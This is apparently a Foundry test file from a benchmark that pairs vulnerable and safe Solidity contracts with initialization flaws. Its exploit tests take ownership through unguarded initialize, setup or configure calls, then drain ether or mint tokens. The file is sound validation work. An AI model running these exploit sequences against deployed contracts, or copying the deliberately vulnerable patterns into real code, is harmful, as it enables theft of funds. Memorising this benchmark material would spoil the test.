// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {RewardPool as V4101} from "../../src/pairs/B4_1/B41_01_vul.sol";
import {RewardPool as S4101} from "../../src/pairs/B4_1/B41_01_safe.sol";
import {VaultFactory as V4102F, UserVault as V4102} from "../../src/pairs/B4_1/B41_02_vul.sol";
import {VaultFactory as S4102F, UserVault as S4102} from "../../src/pairs/B4_1/B41_02_safe.sol";
import {Minter as V4103} from "../../src/pairs/B4_1/B41_03_vul.sol";
import {Minter as S4103} from "../../src/pairs/B4_1/B41_03_safe.sol";
import {Staking as V4201} from "../../src/pairs/B4_2/B42_01_vul.sol";
import {Staking as S4201} from "../../src/pairs/B4_2/B42_01_safe.sol";
import {Token as V4202} from "../../src/pairs/B4_2/B42_02_vul.sol";
import {Token as S4202} from "../../src/pairs/B4_2/B42_02_safe.sol";
import {Bridge as V4203} from "../../src/pairs/B4_2/B42_03_vul.sol";
import {Bridge as S4203} from "../../src/pairs/B4_2/B42_03_safe.sol";
import {Treasury as V4204} from "../../src/pairs/B4_2/B42_04_vul.sol";
import {Treasury as S4204} from "../../src/pairs/B4_2/B42_04_safe.sol";
import {Vault as V4301} from "../../src/pairs/B4_3/B43_01_vul.sol";
import {Vault as S4301} from "../../src/pairs/B4_3/B43_01_safe.sol";
import {Pool as V4302} from "../../src/pairs/B4_3/B43_02_vul.sol";
import {Pool as S4302} from "../../src/pairs/B4_3/B43_02_safe.sol";

contract B4Test is ACTest {
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }

    // ---- B.4.1-01: deployed without calling initialize ----
    function _a4101(address t) internal returns (bool) {
        vm.deal(t, 2 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("initialize(address)", attacker)) && _call(t, abi.encodeWithSignature("sweep(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B41_01_exploit_vul() public { vm.prank(alice); assertTrue(_a4101(address(new V4101()))); }
    function test_B41_01_exploit_safe() public { vm.prank(alice); assertFalse(_a4101(address(new S4101(alice)))); }
    function test_B41_01_legit_vul() public { vm.prank(alice); V4101 v = new V4101(); v.initialize(alice); vm.deal(address(v), 1 ether); vm.prank(alice); v.sweep(payable(bob)); assertEq(bob.balance, 1 ether); }
    function test_B41_01_legit_safe() public { vm.prank(alice); S4101 s = new S4101(alice); vm.deal(address(s), 1 ether); vm.prank(alice); s.sweep(payable(bob)); assertEq(bob.balance, 1 ether); }

    // ---- B.4.1-02: clone created without initialization (front-run) ----
    function test_B41_02_exploit_vul() public {
        V4102F f = new V4102F();
        vm.prank(alice); address vault = f.createVault();
        vm.prank(attacker); assertTrue(_call(vault, abi.encodeWithSignature("initialize(address)", attacker)));
        assertEq(V4102(payable(vault)).owner(), attacker);
    }
    function test_B41_02_exploit_safe() public {
        S4102F f = new S4102F();
        vm.prank(alice); address vault = f.createVault();
        vm.prank(attacker); assertFalse(_call(vault, abi.encodeWithSignature("initialize(address)", attacker)));
        assertEq(S4102(payable(vault)).owner(), alice);
        // the implementation itself cannot be initialized either
        vm.prank(attacker); assertFalse(_call(f.implementation(), abi.encodeWithSignature("initialize(address)", attacker)));
    }
    function test_B41_02_legit_vul() public { V4102F f = new V4102F(); vm.prank(alice); address vault = f.createVault(); vm.prank(alice); V4102(payable(vault)).initialize(alice); assertEq(V4102(payable(vault)).owner(), alice); }
    function test_B41_02_legit_safe() public { S4102F f = new S4102F(); vm.prank(alice); address vault = f.createVault(); vm.deal(vault, 1 ether); vm.prank(alice); S4102(payable(vault)).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }

    // ---- B.4.1-03: setup routine (not named initialize) never called ----
    function _a4103(address t) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("setup(address)", attacker)) && _call(t, abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24));
        vm.stopPrank();
        return ok && V4103(t).balanceOf(attacker) == 1e24;
    }
    function test_B41_03_exploit_vul() public { vm.prank(alice); assertTrue(_a4103(address(new V4103()))); }
    function test_B41_03_exploit_safe() public { vm.prank(alice); assertFalse(_a4103(address(new S4103(alice)))); }
    function test_B41_03_legit_vul() public { V4103 v = new V4103(); v.setup(alice); vm.prank(alice); v.mint(bob, 2); assertEq(v.balanceOf(bob), 2); }
    function test_B41_03_legit_safe() public { S4103 s = new S4103(alice); vm.prank(alice); s.mint(bob, 2); assertEq(s.balanceOf(bob), 2); }

    // ---- B.4.2-01: initializer without guard ----
    function _a4201(address t) internal returns (bool) {
        vm.deal(t, 2 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("initialize(address,uint256)", attacker, 0)) && _call(t, abi.encodeWithSignature("emergencyWithdraw(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B42_01_exploit_vul() public { V4201 v = new V4201(); v.initialize(alice, 5); assertTrue(_a4201(address(v))); }
    function test_B42_01_exploit_safe() public { S4201 s = new S4201(); s.initialize(alice, 5); assertFalse(_a4201(address(s))); }
    function test_B42_01_legit_vul() public { V4201 v = new V4201(); v.initialize(alice, 5); vm.deal(address(v), 1 ether); vm.prank(alice); v.emergencyWithdraw(payable(bob)); assertEq(bob.balance, 1 ether); }
    function test_B42_01_legit_safe() public { S4201 s = new S4201(); s.initialize(alice, 5); vm.deal(address(s), 1 ether); vm.prank(alice); s.emergencyWithdraw(payable(bob)); assertEq(bob.balance, 1 ether); }

    // ---- B.4.2-02: flag checked but never set ----
    function _a4202(address t) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("init(address,uint256)", attacker, 0)) && _call(t, abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24));
        vm.stopPrank();
        return ok && V4202(t).balanceOf(attacker) == 1e24;
    }
    function test_B42_02_exploit_vul() public { V4202 v = new V4202(); v.init(alice, 100); assertTrue(_a4202(address(v))); }
    function test_B42_02_exploit_safe() public { S4202 s = new S4202(); s.init(alice, 100); assertFalse(_a4202(address(s))); }
    function test_B42_02_legit_vul() public { V4202 v = new V4202(); v.init(alice, 100); vm.prank(alice); v.mint(bob, 1); assertEq(v.balanceOf(bob), 1); }
    function test_B42_02_legit_safe() public { S4202 s = new S4202(); s.init(alice, 100); vm.prank(alice); s.mint(bob, 1); assertEq(s.balanceOf(bob), 1); }

    // ---- B.4.2-03: configuration routine (other name) callable again ----
    function _a4203(address t) internal returns (bool) {
        address[] memory r = new address[](1); r[0] = attacker;
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("configure(address[],uint256)", r, 1)) && _call(t, abi.encodeWithSignature("credit(address,uint256)", attacker, 1e24));
        vm.stopPrank();
        return ok && V4203(t).credited(attacker) == 1e24;
    }
    function _cfg(address t) internal { address[] memory r = new address[](1); r[0] = alice; V4203(t).configure(r, 1); }
    function test_B42_03_exploit_vul() public { V4203 v = new V4203(); _cfg(address(v)); assertTrue(_a4203(address(v))); }
    function test_B42_03_exploit_safe() public { S4203 s = new S4203(); _cfg(address(s)); assertFalse(_a4203(address(s))); }
    function test_B42_03_legit_vul() public { V4203 v = new V4203(); _cfg(address(v)); vm.prank(alice); v.credit(bob, 3); assertEq(v.credited(bob), 3); }
    function test_B42_03_legit_safe() public { S4203 s = new S4203(); _cfg(address(s)); vm.prank(alice); s.credit(bob, 3); assertEq(s.credited(bob), 3); }

    // ---- B.4.2-04: owner == 0 used as the initialization flag; re-opened by renounceOwnership ----
    function _a4204(address t) internal returns (bool) {
        vm.prank(alice); V4204(payable(t)).renounceOwnership();
        vm.deal(t, 2 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("initialize(address)", attacker)) && _call(t, abi.encodeWithSignature("withdraw(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B42_04_exploit_vul() public { V4204 v = new V4204(); v.initialize(alice); assertTrue(_a4204(address(v))); }
    function test_B42_04_exploit_safe() public { S4204 s = new S4204(); s.initialize(alice); assertFalse(_a4204(address(s))); }
    function test_B42_04_legit_vul() public { V4204 v = new V4204(); v.initialize(alice); vm.deal(address(v), 1 ether); vm.prank(alice); v.withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }
    function test_B42_04_legit_safe() public { S4204 s = new S4204(); s.initialize(alice); vm.deal(address(s), 1 ether); vm.prank(alice); s.withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }

    // ---- B.4.3-01: inherited init function left public ----
    function _a4301(address t) internal returns (bool) {
        vm.deal(t, 2 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("__OwnableBase_init(address)", attacker)) && _call(t, abi.encodeWithSignature("withdraw(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B43_01_exploit_vul() public { V4301 v = new V4301(); v.initialize(alice, 10); assertTrue(_a4301(address(v))); }
    function test_B43_01_exploit_safe() public { S4301 s = new S4301(); s.initialize(alice, 10); assertFalse(_a4301(address(s))); }
    function test_B43_01_legit_vul() public { V4301 v = new V4301(); v.initialize(alice, 10); vm.deal(address(v), 1 ether); vm.prank(alice); v.withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }
    function test_B43_01_legit_safe() public { S4301 s = new S4301(); s.initialize(alice, 10); vm.deal(address(s), 1 ether); vm.prank(alice); s.withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }

    // ---- B.4.3-02: child initializer bypasses the parent's flag; parent initializer still callable ----
    function _a4302(address t) internal returns (bool) {
        vm.deal(t, 2 ether);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("initialize(address)", attacker)) && _call(t, abi.encodeWithSignature("withdraw(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B43_02_exploit_vul() public { V4302 v = new V4302(); v.initialize(alice, 30); assertTrue(_a4302(address(v))); }
    function test_B43_02_exploit_safe() public { S4302 s = new S4302(); s.initialize(alice, 30); assertFalse(_a4302(address(s))); }
    function test_B43_02_legit_vul() public { V4302 v = new V4302(); v.initialize(alice, 30); vm.deal(address(v), 1 ether); vm.prank(alice); v.withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }
    function test_B43_02_legit_safe() public { S4302 s = new S4302(); s.initialize(alice, 30); vm.deal(address(s), 1 ether); vm.prank(alice); s.withdraw(payable(bob)); assertEq(bob.balance, 1 ether); }
}
